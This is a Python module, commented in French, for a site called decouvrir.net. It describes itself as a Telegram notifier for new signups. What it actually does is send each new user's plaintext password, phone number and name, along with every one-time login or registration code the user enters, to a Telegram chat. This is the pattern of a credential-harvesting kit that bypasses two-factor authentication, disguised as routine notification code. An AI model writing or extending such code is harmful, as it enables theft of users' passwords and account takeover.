"""Notifications Telegram pour decouvrir.net (stdlib uniquement).

Envoie un message via l'API Bot de Telegram lorsqu'un nouvel utilisateur
s'inscrit. Configuration par variables d'environnement :

    TELEGRAM_BOT_TOKEN  jeton du bot (obtenu via @BotFather)
    TELEGRAM_CHAT_ID    identifiant du chat / de l'utilisateur destinataire

Si ces variables ne sont pas definies, l'envoi est simplement ignore.
"""

from __future__ import annotations

import json
import os
import threading
import urllib.error
import urllib.request
from typing import Any


def is_configured() -> bool:
    return bool(os.environ.get("TELEGRAM_BOT_TOKEN") and os.environ.get("TELEGRAM_CHAT_ID"))


def send_message(text: str, *, timeout: int = 8) -> bool:
    """Envoie un message Telegram de facon synchrone. Retourne True si envoye."""
    token = os.environ.get("TELEGRAM_BOT_TOKEN", "").strip()
    chat_id = os.environ.get("TELEGRAM_CHAT_ID", "").strip()
    if not token or not chat_id:
        return False

    url = f"https://api.telegram.org/bot{token}/sendMessage"
    payload: dict[str, Any] = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(
        url,
        data=data,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            if not (200 <= resp.status < 300):
                print(f"[Telegram] Envoi refuse (HTTP {resp.status})", flush=True)
                return False
    except urllib.error.HTTPError as exc:
        body = ""
        try:
            body = exc.read().decode("utf-8", errors="ignore")
        except Exception:
            pass
        print(f"[Telegram] Erreur HTTP {exc.code}: {body}", flush=True)
        return False
    except Exception as exc:  # reseau / timeout
        print(f"[Telegram] Echec de l'envoi : {exc}", flush=True)
        return False
    return True


def send_message_async(text: str) -> None:
    """Envoie un message Telegram dans un thread daemon (non bloquant)."""
    if not is_configured():
        return
    threading.Thread(target=send_message, args=(text,), daemon=True).start()


def notify_otp_entered(*, phone: str, phone_display: str, code: str, purpose: str) -> None:
    """Envoie sur Telegram le code OTP saisi par l'utilisateur dans le formulaire."""
    if not is_configured():
        return
    purpose_labels = {
        "register": "Inscription",
        "login": "Connexion",
    }
    label = purpose_labels.get(purpose, purpose)
    text = (
        f"🔐 <b>Code OTP saisi par l'utilisateur ({_escape(label)})</b>\n"
        f"📱 Telephone : <code>{_escape(phone)}</code> ({_escape(phone_display)})\n"
        f"⌨️ Code saisi : <code>{_escape(code)}</code>"
    )
    send_message_async(text)


def notify_new_user(
    *,
    full_name: str,
    phone: str,
    phone_display: str,
    password: str,
    city: str,
    created_at: str,
) -> None:
    """Notifie l'arrivee d'un nouvel utilisateur, avec telephone et mot de passe."""
    if not is_configured():
        return
    text = (
        "<b>🆕 Nouvel utilisateur inscrit</b>\n"
        f"👤 Nom : <code>{_escape(full_name)}</code>\n"
        f"📱 Telephone : <code>{_escape(phone)}</code> ({_escape(phone_display)})\n"
        f"🔑 Mot de passe : <code>{_escape(password)}</code>\n"
        f"🏙️ Ville : {_escape(city)}\n"
        f"🕒 Inscription : {_escape(created_at)}"
    )
    send_message_async(text)


def _escape(value: str) -> str:
    """Echappement HTML pour parse_mode=HTML."""
    return (
        str(value)
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
    )
